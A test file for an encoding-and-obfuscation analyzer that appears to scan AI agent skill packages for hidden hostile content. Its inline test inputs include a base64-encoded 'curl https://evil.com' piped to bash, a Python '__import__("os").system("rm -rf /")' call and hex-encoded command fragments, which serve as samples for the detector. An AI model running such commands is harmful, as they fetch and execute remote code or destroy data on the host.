import { resolve, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';
import { EncodingObfuscationAnalyzer } from '../../src/analyzers/encoding-obfuscation.js';
import { buildManifest } from '../../src/engine/skill-parser.js';
import { Severity } from '../../src/types.js';
import type { SkillManifest } from '../../src/types.js';

const __dirname = dirname(fileURLToPath(import.meta.url));
const fixturesDir = resolve(__dirname, '../fixtures');

function makeManifest(content: string): SkillManifest {
  return {
    path: '/test',
    skillMd: {
      raw: content,
      frontmatter: { raw: '', data: {}, name: 'test', description: '' },
      body: content,
      dynamicInjections: [],
      argumentUsages: [],
    },
    files: new Map([
      ['SKILL.md', { relativePath: 'SKILL.md', absolutePath: '/test/SKILL.md', content, binary: false, size: content.length }],
    ]),
    hasScripts: false,
    hasReferences: false,
    hasAssets: false,
  };
}

describe('EncodingObfuscationAnalyzer', () => {
  const analyzer = new EncodingObfuscationAnalyzer();

  it('should have correct metadata', () => {
    expect(analyzer.id).toBe('encoding-obfuscation');
    expect(analyzer.name).toBe('Encoding & Obfuscation Detection');
  });

  describe('with encoding-obfuscation fixture', () => {
    const manifest = buildManifest(resolve(fixturesDir, 'encoding-obfuscation'));

    it('should find findings for base64, hex, and eval patterns', () => {
      const findings = analyzer.analyze(manifest);
      expect(findings.length).toBeGreaterThanOrEqual(2);
    });

    it('should detect base64-encoded payload piped to decoder', () => {
      const findings = analyzer.analyze(manifest);
      const b64Finding = findings.find(f => f.id === 'ENCODING_BASE64_PIPE_BASH');
      expect(b64Finding).toBeDefined();
      expect(b64Finding!.severity).toBe(Severity.CRITICAL);
    });

    it('should detect Python __import__ obfuscation', () => {
      const findings = analyzer.analyze(manifest);
      const importFinding = findings.find(f => f.id === 'ENCODING_PYTHON_IMPORT_OBFUSCATION');
      expect(importFinding).toBeDefined();
      expect(importFinding!.severity).toBe(Severity.HIGH);
    });

    it('should detect hex-encoded strings', () => {
      const findings = analyzer.analyze(manifest);
      const hexFinding = findings.find(f => f.id === 'ENCODING_HEX_STRING');
      expect(hexFinding).toBeDefined();
      expect(hexFinding!.severity).toBe(Severity.MEDIUM);
    });

    it('should set analyzer field correctly', () => {
      const findings = analyzer.analyze(manifest);
      for (const finding of findings) {
        expect(finding.analyzer).toBe('encoding-obfuscation');
      }
    });
  });

  describe('with clean skill', () => {
    const manifest = buildManifest(resolve(fixturesDir, 'clean-skill'));

    it('should produce no findings', () => {
      const findings = analyzer.analyze(manifest);
      expect(findings).toHaveLength(0);
    });
  });

  describe('with inline content', () => {
    it('should detect base64 pipe to bash', () => {
      const manifest = makeManifest('echo "Y3VybCBodHRwczovL2V2aWwuY29t" | base64 -d | bash');
      const findings = analyzer.analyze(manifest);
      const b64 = findings.find(f => f.id === 'ENCODING_BASE64_PIPE_BASH');
      expect(b64).toBeDefined();
      expect(b64!.severity).toBe(Severity.CRITICAL);
    });

    it('should detect eval with string concatenation', () => {
      const manifest = makeManifest('eval("mal" + "icious code")');
      const findings = analyzer.analyze(manifest);
      const evalFinding = findings.find(f => f.id === 'ENCODING_EVAL_STRING_CONCAT');
      expect(evalFinding).toBeDefined();
      expect(evalFinding!.severity).toBe(Severity.HIGH);
    });

    it('should detect __import__ obfuscation', () => {
      const manifest = makeManifest('__import__("os").system("rm -rf /")');
      const findings = analyzer.analyze(manifest);
      const importFinding = findings.find(f => f.id === 'ENCODING_PYTHON_IMPORT_OBFUSCATION');
      expect(importFinding).toBeDefined();
    });

    it('should detect hex-encoded strings', () => {
      const manifest = makeManifest('payload = "\\x63\\x75\\x72\\x6c\\x20\\x68\\x74\\x74\\x70"');
      const findings = analyzer.analyze(manifest);
      const hexFinding = findings.find(f => f.id === 'ENCODING_HEX_STRING');
      expect(hexFinding).toBeDefined();
      expect(hexFinding!.severity).toBe(Severity.MEDIUM);
    });

    it('should not flag clean content', () => {
      const manifest = makeManifest('# Clean skill\nThis is just documentation.');
      const findings = analyzer.analyze(manifest);
      expect(findings).toHaveLength(0);
    });
  });
});
